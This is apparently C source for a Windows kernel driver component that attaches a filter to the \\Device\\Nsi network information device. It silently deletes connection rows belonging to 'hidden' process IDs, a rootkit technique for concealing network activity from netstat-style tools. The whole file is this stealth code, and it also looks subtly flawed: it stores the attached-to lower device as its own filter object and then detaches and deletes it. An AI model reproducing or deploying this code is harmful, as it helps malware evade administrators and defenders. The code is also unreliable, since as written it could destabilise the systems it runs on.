#include "RhMon.h"

/* Fixes vs. the original sketch: the filter device is actually attached to
   \\Device\\Nsi (IoAttachDeviceToDeviceStack) and dispatch forwards to the
   lower device; the sketch never attached it, so no IRP would ever arrive. */

PDEVICE_OBJECT g_NsiFilter = NULL;
static PDEVICE_OBJECT g_Nsi = NULL;
static BOOLEAN g_Attached = FALSE;

static BOOLEAN RhmonRowHidden(PUCHAR row, ULONG rowLen)
{
    static const ULONG cand[] = { 0x14, 0x18, 0x08, 0x10, 0x1C };
    for (ULONG i = 0; i < ARRAYSIZE(cand); i++) {
        if (cand[i] + sizeof(ULONG) > rowLen) continue;
        if (RhmonPidHidden(*(ULONG *)(row + cand[i]))) return TRUE;
    }
    return FALSE;
}

static NTSTATUS RhmonNsiCompletion(PDEVICE_OBJECT dev, PIRP irp, PVOID ctx)
{
    PUCHAR buf;
    ULONG rowSize, count, off = 0, kept = 0, dropped = 0;
    UNREFERENCED_PARAMETER(dev); UNREFERENCED_PARAMETER(ctx);

    if (!NT_SUCCESS(irp->IoStatus.Status) || irp->IoStatus.Information < 0x18) return STATUS_SUCCESS;
    buf = (PUCHAR)irp->AssociatedIrp.SystemBuffer;
    if (!buf) return STATUS_SUCCESS;

    rowSize = *(ULONG *)buf;
    count   = *(ULONG *)(buf + 0x10);
    if (rowSize < 0x18 || rowSize > 0x200 || !count) return STATUS_SUCCESS;

    for (ULONG i = 0; i < count; i++) {
        PUCHAR row = buf + 0x18 + (SIZE_T)i * rowSize;
        if (RhmonRowHidden(row, rowSize)) { dropped++; continue; }
        if (off != (ULONG)(row - (buf + 0x18))) RtlMoveMemory(buf + 0x18 + off, row, rowSize);
        off += rowSize;
        kept++;
    }
    if (dropped) {
        *(ULONG *)(buf + 0x10) = kept;
        irp->IoStatus.Information = 0x18 + off;
        RhmonBumpNsi();
    }
    return STATUS_SUCCESS;
}

NTSTATUS RhmonNsiDispatch(PDEVICE_OBJECT dev, PIRP irp)
{
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(irp);
    PDEVICE_OBJECT lower = IoGetLowerDeviceObject(dev);
    UNREFERENCED_PARAMETER(dev);
    if (!lower) lower = g_Nsi;
    if (sp->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        IoCopyCurrentIrpStackLocationToNext(irp);
        IoSetCompletionRoutine(irp, RhmonNsiCompletion, NULL, TRUE, TRUE, TRUE);
        return IoCallDriver(lower, irp);
    }
    IoSkipCurrentIrpStackLocation(irp);
    return IoCallDriver(lower, irp);
}

NTSTATUS RhmonInitNsi(VOID)
{
    UNICODE_STRING nsi = RTL_CONSTANT_STRING(L"\\Device\\Nsi");
    NTSTATUS st = IoGetDeviceObjectPointer(&nsi, FILE_ALL_ACCESS, NULL, &g_Nsi);
    if (!NT_SUCCESS(st)) return st;
    st = IoCreateDevice(g_DriverObj, 0, NULL, FILE_DEVICE_NETWORK, 0, FALSE, &g_NsiFilter);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(g_Nsi); g_Nsi = NULL; return st; }
    g_NsiFilter->StackSize = g_Nsi->StackSize + 1;
    {
        PDEVICE_OBJECT top = IoAttachDeviceToDeviceStack(g_NsiFilter, g_Nsi);
        if (!top) {
            IoDeleteDevice(g_NsiFilter); g_NsiFilter = NULL;
            ObDereferenceObject(g_Nsi); g_Nsi = NULL;
            return STATUS_UNSUCCESSFUL;
        }
        g_NsiFilter = top;
    }
    g_Attached = TRUE;
    ClearFlag(g_NsiFilter->Flags, DO_DEVICE_INITIALIZING);
    return STATUS_SUCCESS;
}

VOID RhmonTeardownNsi(VOID)
{
    if (g_NsiFilter && g_Attached) { IoDetachDevice(g_NsiFilter); g_Attached = FALSE; }
    if (g_NsiFilter) { IoDeleteDevice(g_NsiFilter); g_NsiFilter = NULL; }
    if (g_Nsi) { ObDereferenceObject(g_Nsi); g_Nsi = NULL; }
}
